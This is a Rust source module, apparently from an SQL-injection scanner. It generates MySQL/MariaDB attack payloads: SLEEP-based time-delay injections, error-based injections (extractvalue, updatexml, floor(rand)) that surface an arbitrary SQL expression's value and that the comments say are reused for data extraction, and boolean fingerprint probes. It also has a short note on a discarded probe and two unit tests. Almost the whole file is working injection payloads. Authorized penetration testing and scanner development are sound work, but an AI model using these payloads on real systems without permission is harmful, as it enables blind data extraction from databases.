//! MySQL/MariaDB-specific payloads: time-delay, error-forcing, and the active
//! fingerprint probes used to confirm the backend.

/// Conditional time-delay payloads. `{DELAY}` is replaced with the number of
/// seconds. A detectable delay in the response confirms time-based blind SQLi.
pub fn time_delay_payloads(delay: u32) -> Vec<String> {
    vec![
        format!(" AND SLEEP({delay})"),
        format!(" OR SLEEP({delay})"),
        format!(" AND (SELECT {delay} FROM (SELECT SLEEP({delay}))x)"),
        format!(" AND SLEEP({delay})-- -"),
        format!(";SELECT SLEEP({delay})-- -"),
    ]
}

/// Error-based payloads that leak output into a DBMS error message. v0.1 uses
/// them for detection/fingerprinting; v0.2 reuses them for extraction. The
/// `{EXPR}` placeholder is the SQL expression whose value should surface.
pub fn error_payloads(expr: &str) -> Vec<String> {
    vec![
        // extractvalue (MySQL >= 5.1)
        format!(" AND extractvalue(1,concat(0x7e,({expr})))"),
        // updatexml (MySQL >= 5.1)
        format!(" AND updatexml(1,concat(0x7e,({expr})),1)"),
        // double-query / floor(rand) (MySQL >= 4.1)
        format!(
            " AND (SELECT 1 FROM(SELECT COUNT(*),concat(0x7e,({expr}),0x7e,floor(rand(0)*2))x \
             FROM information_schema.plugins GROUP BY x)a)"
        ),
    ]
}

/// Expression that evaluates to the MySQL version banner, wrapped so the
/// surrounding error payload can surface it.
pub fn version_expr() -> &'static str {
    "version()"
}

/// Active fingerprint probes unique (or near-unique) to MySQL. Each is a
/// boolean condition that is TRUE only on MySQL/MariaDB; pairing the TRUE and
/// an always-FALSE variant distinguishes MySQL from other backends.
///
/// The one-time inline version-comment probe (`/*!50000...*/`) was removed:
/// verified live against PostgreSQL and MSSQL, it produced a false positive —
/// every mainstream engine treats `/* ... */` as an ordinary comment
/// regardless of the `!NNNNN` marker, so the true/false divergence came from
/// the leading `1=1`/`1=2` outside the comment, not from MySQL executing the
/// version-gated content. It never proved MySQL at all.
pub fn fingerprint_probes() -> &'static [(&'static str, &'static str)] {
    &[
        // CONNECTION_ID() exists on MySQL.
        (
            " AND CONNECTION_ID()=CONNECTION_ID()",
            " AND CONNECTION_ID()=0",
        ),
        // LENGTH(@@version): MySQL has both; MSSQL has @@version but not
        // LENGTH() (it's LEN()), and no other back-end has @@version at all.
        (" AND LENGTH(@@version)>0", " AND LENGTH(@@version)<0"),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn time_payloads_interpolate_delay() {
        let p = time_delay_payloads(5);
        assert!(p.iter().any(|s| s.contains("SLEEP(5)")));
        assert!(p.iter().all(|s| !s.contains("{DELAY}")));
    }

    #[test]
    fn error_payloads_interpolate_expr() {
        let p = error_payloads("version()");
        assert!(p.iter().any(|s| s.contains("extractvalue")));
        assert!(p.iter().all(|s| s.contains("version()")));
    }
}
